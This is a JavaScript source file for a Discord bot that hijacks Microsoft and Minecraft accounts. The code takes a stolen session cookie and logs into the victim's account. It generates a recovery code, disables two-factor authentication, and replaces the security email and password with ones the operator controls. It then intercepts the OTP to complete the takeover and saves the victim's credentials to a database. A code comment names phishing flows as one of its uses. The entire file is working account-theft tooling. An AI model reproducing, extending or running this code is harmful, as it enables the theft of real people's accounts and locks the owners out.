const { ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");
const HttpClient = require("../process/HttpClient");
const getCookies = require("./getCookies");
const polishHost = require("./polishHost");
const loginHelper = require("./loginhelper");
const cookies = require("./Cookies/cookies");
const securityInformation = require("./securityInformation");
const disableTfa = require("./disableTfa");
const recoveryCode = require("./recoveryCode");
const recoveryCodeSecure = require("./recoveryCodeSecure");
const login = require("./login");
const secure = require("./recodesecure");
const getsecureinfo = require("./recode/getsecureinfo");
const autonotifier = require("./recode/autonotifier");
const { getRotateDomainLabel } = require("../emails/mailApiClient");
const getCredentials = require("../info/getCredentials");
const sendotp = require("./sendotp");
const { getEmailDescription } = require("../utils/getEmailDescription");
const listAccount = require("../accounts/listAccount");
const insertaccount = require("../../../db/insertaccount");
const { failedembed } = require("../embeds/embedhandler");
const { getAcc, initializesecure, updateStatus } = require("../process/helpers");
const { queryParams } = require("../../../db/database");
const { createOwnedAction } = require("../security/authz");
const generate = require("../generate");

/**
 * Load, auto-initialize, and normalize `secureconfig` for a Discord user.
 */
async function loadUserSecureSettings(dbExec, userId) {
    const exec = typeof dbExec === "function" ? dbExec : queryParams;
    const defaultRotate = getRotateDomainLabel();

    let settings = await exec(`SELECT * FROM secureconfig WHERE user_id=?`, [userId]);
    if (!settings || settings.length === 0) {
        await exec(`INSERT OR IGNORE INTO secureconfig (user_id, domain) VALUES (?, ?)`, [userId, defaultRotate]);
        settings = await exec(`SELECT * FROM secureconfig WHERE user_id=?`, [userId]);
    }
    if (!settings || settings.length === 0) {
        return {
            user_id: userId,
            auto_secure: 1,
            change_ign: 0,
            multiplayer: 1,
            secureifnomc: 1,
            checkban: 1,
            subscribemail: 1,
            domain: defaultRotate
        };
    }

    const row = settings[0];
    if (row?.domain && (row.domain.includes("thapcamstore") || row.domain.trim() === "" || (row.domain.includes("Rotate") && row.domain !== defaultRotate))) {
        exec(`UPDATE secureconfig SET domain = ? WHERE user_id = ?`, [defaultRotate, userId]).catch(() => {});
        row.domain = defaultRotate;
    }
    return row;
}

async function buildFailureAcc(host, uid, status, email = null, extra = {}) {
    const acc = await getAcc();
    acc.uid = uid;
    acc.loginCookie = host;
    acc.status = status || "failed";
    if (email) acc.oldEmail = email;

    const statusLabelMap = {
        locked: "Locked!",
        down: "Microsoft services are down!",
        child: "Child landing, try login via auth!",
        unauthed: "unauthed",
        auth_failed: "unauthed",
        invalid_session: "unauthed",
        cookie_failed: "unauthed"
    };

    const label = statusLabelMap[status];
    if (label) {
        acc.email = label;
        acc.secEmail = status === "child" ? "Child landing!" : label;
        acc.recoveryCode = extra.recoveryCode || (status === "child" ? "Child landing!" : label);
        acc.password = status === "child" ? "Child landing!" : label;
        if (status === "locked" || status === "down") {
            acc.ssid = label;
        }
    } else {
        acc.email = email || acc.email;
        if (extra.recoveryCode) acc.recoveryCode = extra.recoveryCode;
        if (extra.reason) acc.secEmail = extra.reason;
    }
    acc.recoverydata = {
        email: email || acc.email || null,
        recovery: extra.recoveryCode || acc.recoveryCode || null,
        secemail: acc.secEmail || null,
        password: acc.password || null
    };
    return acc;
}

/**
 * Pick the OtcLoginEligibleProof matching `targetSecEmail` (prefix + domain),
 * falling back to the first proof if Microsoft did not return a masked match.
 */
function pickSecEmailProof(proofs, targetSecEmail) {
    if (!Array.isArray(proofs) || proofs.length === 0) return null;
    if (!targetSecEmail || !targetSecEmail.includes("@")) return proofs[0];

    const [localPart, domainPart] = String(targetSecEmail).toLowerCase().trim().split("@");
    const prefix2 = localPart.slice(0, 2);
    const matched = proofs.find((p) => {
        const display = String(p?.display || p?.data || "").toLowerCase().trim();
        if (!display.includes("@")) return false;
        const [dLocal, dDomain] = display.split("@");
        return dDomain === domainPart && (!prefix2 || dLocal.startsWith(prefix2[0]));
    });
    return matched || proofs[0];
}

async function couldntFullSecure(interaction, data, reason, uid) {
    const recsecId = generate(32);
    await createOwnedAction(queryParams, {
        id: recsecId,
        action: `copyrec|${interaction.user.id}|${data.email2}|${data.secEmail}|${data.password}|${data.recoveryCode}`,
        ownerId: interaction.user.id
    });

    if (uid) {
        await updateStatus(uid, "status", `Failed: ${reason}`).catch(() => {});
    }

    const msg = {
        embeds: [
            new EmbedBuilder()
                .setTitle(`⚠️ Couldn't full-secure: ${reason}`)
                .setDescription("Account details below (click button to copy):")
                .addFields(
                    { name: "Email", value: "```\n" + data.email2 + "\n```", inline: true },
                    { name: "Security Email", value: "```\n" + data.secEmail + "\n```", inline: true },
                    { name: "Password", value: "```\n" + data.password + "\n```", inline: false },
                    { name: "Recovery Code", value: "```\n" + data.recoveryCode + "\n```", inline: false }
                )
                .setColor(0xe67e22)
        ],
        components: [
            new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setCustomId(`copyrec|${recsecId}`)
                    .setLabel("📋 Copy Text")
                    .setStyle(ButtonStyle.Secondary)
            )
        ],
        ephemeral: true
    };

    await interaction.user.send(msg).catch(() => {});
    return interaction.editReply(msg).catch(() => {});
}

/**
 * Step 1: Log into the Microsoft account ONLY to extract/generate a 25-character
 * recovery code and disable 2FA (if enabled) — without mutating aliases, passkeys,
 * profile info, or Minecraft state.
 */
async function extractRecoveryCodeFromHost(host, uid = null) {
    const http = new HttpClient();
    const cookieResult = await getCookies();
    if (!cookieResult) {
        return { ok: false, status: "cookie_failed", message: "Failed to initialize Microsoft login cookies." };
    }

    const [apiCanary, amsc] = cookieResult;
    let msauth = host;
    try {
        msauth = await polishHost(host, amsc);
    } catch (error) {
        if (error.response && error.response.status === 400) {
            return { ok: false, status: "invalid_session", message: "Invalid session while logging into account." };
        }
        msauth = host;
    }

    if (msauth === "locked") {
        return { ok: false, status: "locked", message: "Account is locked!" };
    }
    if (msauth === "down") {
        return { ok: false, status: "down", message: "Microsoft services are down!" };
    }

    http.setCookie(`__Host-MSAAUTH=${msauth}`);
    http.setCookie(`__Host-MSAAUTHP=${msauth}`);
    http.setCookie(`amsc=${amsc}`);

    let loginStatus;
    try {
        loginStatus = await loginHelper(http);
    } catch (error) {
        if (error.response && error.response.status === 400) {
            return { ok: false, status: "auth_failed", message: "Authentication failed!" };
        }
        loginStatus = "unauthed";
    }

    if (loginStatus === "locked") {
        return { ok: false, status: "locked", message: "Account is locked!" };
    }
    if (loginStatus === "child") {
        return { ok: false, status: "child", message: "Child landing, try login via auth!" };
    }

    const cookiedata = await cookies(http);
    if (!cookiedata || !cookiedata.cookies || cookiedata.status === "unauthed") {
        return { ok: false, status: "unauthed", message: "Failed to obtain security cookies (unauthed)." };
    }

    const tokenobj = {
        apiCanary,
        amsc,
        amrp: cookiedata.cookies.amrp,
        amc: cookiedata.cookies.amc,
        jwt: cookiedata.cookies.jwt
    };

    let securityParameters = null;
    for (let i = 0; i < 3; i++) {
        try {
            securityParameters = await securityInformation(http);
            if (securityParameters && securityParameters.netId) break;
        } catch {}
    }

    if (!securityParameters?.netId) {
        return { ok: false, status: "no_netid", message: "Couldn't read account security parameters (netId missing)." };
    }

    // Step 1a: Extract/generate Recovery Code FIRST (before disabling 2FA or mutating proofs)
    let extractedRecovery = null;
    for (let attempt = 0; attempt < 2; attempt++) {
        try {
            const candidate = await recoveryCode(http, securityParameters.netId, apiCanary, tokenobj);
            if (candidate && typeof candidate === "string" && candidate.includes("-")) {
                extractedRecovery = candidate.trim();
                break;
            }
        } catch {}
    }

    // Step 1b: Disable 2FA so recoveryCodeSecure can succeed cleanly
    await disableTfa(http, apiCanary).catch(() => false);

    // Fallback: if GenerateRecoveryCode required 2FA to be off first, retry once after disableTfa
    if (!extractedRecovery) {
        try {
            const candidate = await recoveryCode(http, securityParameters.netId, apiCanary, tokenobj);
            if (candidate && typeof candidate === "string" && candidate.includes("-")) {
                extractedRecovery = candidate.trim();
            }
        } catch {}
    }

    if (!extractedRecovery) {
        return { ok: false, status: "no_recovery", message: "Couldn't generate or extract a Recovery Code from this account." };
    }

    if (uid) {
        await updateStatus(uid, "recoverycode", extractedRecovery).catch(() => {});
    }

    return {
        ok: true,
        recoveryCode: extractedRecovery,
        targetEmail: securityParameters.email || null,
        netId: securityParameters.netId,
        apiCanary,
        http
    };
}

/**
 * Shared 2-step host securing pipeline used by BOTH mainbot and child bots (/secure modals,
 * phishing flows, retry button, and web OTP endpoints):
 *   1) Log in ONLY to extract Recovery Code + disable 2FA
 *   2) Re-secure via recoveryCodeSecure (new secEmail + password)
 *   3) Log in via OTP sent to the newly attached secEmail and finish secure(newHost)
 */
async function secureHostViaRecovery({ host, email = null, mcign = null, settings, uid, ownerId = null }) {
    await initializesecure(uid);
    await updateStatus(uid, "msauth", host).catch(() => {});
    if (email) {
        await updateStatus(uid, "email", email).catch(() => {});
    }
    await updateStatus(uid, "status", "Logging in to extract recovery code...").catch(() => {});

    const extracted = await extractRecoveryCodeFromHost(host, uid);
    if (!extracted.ok) {
        await updateStatus(uid, "status", `Failed: ${extracted.message}`).catch(() => {});
        const acc = await buildFailureAcc(host, uid, extracted.status, email, { reason: extracted.message });
        return { ok: false, status: extracted.status, message: extracted.message, acc };
    }

    const recoveryEmail = extracted.targetEmail || email;
    if (!recoveryEmail) {
        const msg = `Extracted recovery code \`${extracted.recoveryCode}\`, but couldn't determine account email.`;
        await updateStatus(uid, "status", `Failed: ${msg}`).catch(() => {});
        const acc = await buildFailureAcc(host, uid, "no_email", email, { recoveryCode: extracted.recoveryCode, reason: msg });
        return { ok: false, status: "no_email", message: msg, extracted, acc };
    }

    await updateStatus(uid, "email", recoveryEmail).catch(() => {});
    await updateStatus(uid, "status", "Extracted recovery code & disabled 2FA. Re-securing with recovery code...").catch(() => {});

    let { secEmail, password } = await getsecureinfo(settings);
    let recData = await recoveryCodeSecure(recoveryEmail, extracted.recoveryCode, secEmail, password);

    if (recData === "tfa") {
        await disableTfa(extracted.http, extracted.apiCanary).catch(() => false);
        recData = await recoveryCodeSecure(recoveryEmail, extracted.recoveryCode, secEmail, password);
    } else if (recData === "same") {
        ({ secEmail, password } = await getsecureinfo(settings));
        recData = await recoveryCodeSecure(recoveryEmail, extracted.recoveryCode, secEmail, password);
    }

    if (!recData || typeof recData !== "object" || !recData.email2 || !recData.secEmail || !recData.password || !recData.recoveryCode) {
        const errReason = typeof recData === "string"
            ? `Recovery-code re-secure rejected (${recData}). Extracted recovery code: \`${extracted.recoveryCode}\``
            : `Recovery-code re-secure failed. Extracted recovery code: \`${extracted.recoveryCode}\``;
        await updateStatus(uid, "status", `Failed: ${errReason}`).catch(() => {});
        const acc = await buildFailureAcc(host, uid, "recsecure_failed", recoveryEmail, {
            recoveryCode: extracted.recoveryCode,
            reason: errReason
        });
        return { ok: false, status: "recsecure_failed", message: errReason, extracted, acc };
    }

    await updateStatus(uid, "recoverycode", recData.recoveryCode).catch(() => {});
    await updateStatus(uid, "secemail", recData.secEmail).catch(() => {});
    await updateStatus(uid, "password", recData.password).catch(() => {});

    const notifyTarget = ownerId || settings?.user_id;
    if (notifyTarget) {
        await autonotifier(settings?.subscribemail ?? 1, notifyTarget, recData.secEmail).catch(() => {});
    }

    await updateStatus(uid, "status", "Waiting for OTP on new security email to finish full secure...").catch(() => {});

    const buildPartialResult = async (reason) => {
        const partialAcc = await getAcc();
        partialAcc.uid = uid;
        partialAcc.loginCookie = host;
        partialAcc.email = recData.email2;
        partialAcc.oldEmail = recoveryEmail;
        partialAcc.secEmail = recData.secEmail;
        partialAcc.password = recData.password;
        partialAcc.recoveryCode = recData.recoveryCode;
        partialAcc.mc = "Unknown";
        partialAcc.aftersecure = true;
        partialAcc.recoverydata = {
            email: recData.email2,
            recovery: recData.recoveryCode,
            secemail: recData.secEmail,
            password: recData.password
        };
        return {
            ok: false,
            partial: true,
            status: "followup_otp_failed",
            message: reason,
            recData,
            acc: partialAcc
        };
    };

    try {
        const time = Date.now();
        const profiles = await getCredentials(recData.email2, false);
        const secEmailProof = pickSecEmailProof(profiles?.Credentials?.OtcLoginEligibleProofs, recData.secEmail);
        if (!secEmailProof?.data) {
            return await buildPartialResult("Failed to find newly attached sec email proof.");
        }

        const otpSent = await sendotp(recData.email2, secEmailProof.data);
        if (!otpSent) {
            return await buildPartialResult("Couldn't send OTP code to new security email!");
        }

        let code = null;
        const deadline = Date.now() + 120000;
        while (Date.now() < deadline) {
            try {
                code = await getEmailDescription(time, recData.secEmail, true);
                if (code) break;
            } catch {}
            await new Promise(r => setTimeout(r, 3000));
        }

        if (!code) {
            return await buildPartialResult("OTP email wasn't captured in time.");
        }

        const newHost = await login({ email: recData.email2, id: secEmailProof.data, code }, null);
        if (!newHost) {
            return await buildPartialResult("OTP login with newly secured email failed.");
        }

        const acc = await secure(newHost, settings, uid, mcign, {
            preSecuredData: {
                ...recData,
                initialRecoveryCode: extracted.recoveryCode
            }
        });
        return { ok: true, acc, recData };
    } catch (err) {
        console.error("[OTP_RECOVERY_FLOW] Error completing full secure after recovery:", err);
        return await buildPartialResult(err.message || "Unexpected error during full secure");
    }
}

/**
 * Discord modal wrapper for /secure flows (otpsecure, zygersecure, authsecure).
 */
async function secureViaExtractedRecovery({ client, interaction, host, email = null, mcign = null, settings, uid }) {
    const result = await secureHostViaRecovery({
        host,
        email,
        mcign,
        settings,
        uid,
        ownerId: interaction.user.id
    });

    if (!result.ok) {
        if (result.partial && result.recData) {
            return couldntFullSecure(interaction, result.recData, result.message, uid);
        }
        const failTitle = result.status === "recsecure_failed"
            ? "⚠️ Re-securing via Recovery Code Failed"
            : "❌ Login / Recovery Extraction Failed";
        const failColor = result.status === "recsecure_failed" ? 0xe67e22 : 0xff0000;
        const errMsg = {
            embeds: [
                new EmbedBuilder()
                    .setTitle(failTitle)
                    .setDescription(result.message || "Failed to extract recovery code and re-secure account.")
                    .setColor(failColor)
            ],
            components: []
        };
        await interaction.user.send(errMsg).catch(() => {});
        return interaction.editReply(errMsg).catch(() => {});
    }

    const acc = result.acc;
    await insertaccount(acc, uid, interaction.user.id, settings.secureifnomc);

    const failedmsg = await failedembed(acc, uid);
    if (failedmsg.failed) {
        await interaction.followUp(failedmsg.failedmsg).catch(() => {});
        await interaction.user.send(failedmsg.failedmsg).catch(() => {});
        return;
    }

    const accountmessage = await listAccount(acc, uid, client, interaction);
    await interaction.user.send(accountmessage).catch(() => {});
    await interaction.editReply(accountmessage).catch(() => {});
}

module.exports = {
    loadUserSecureSettings,
    pickSecEmailProof,
    extractRecoveryCodeFromHost,
    secureHostViaRecovery,
    secureViaExtractedRecovery
};
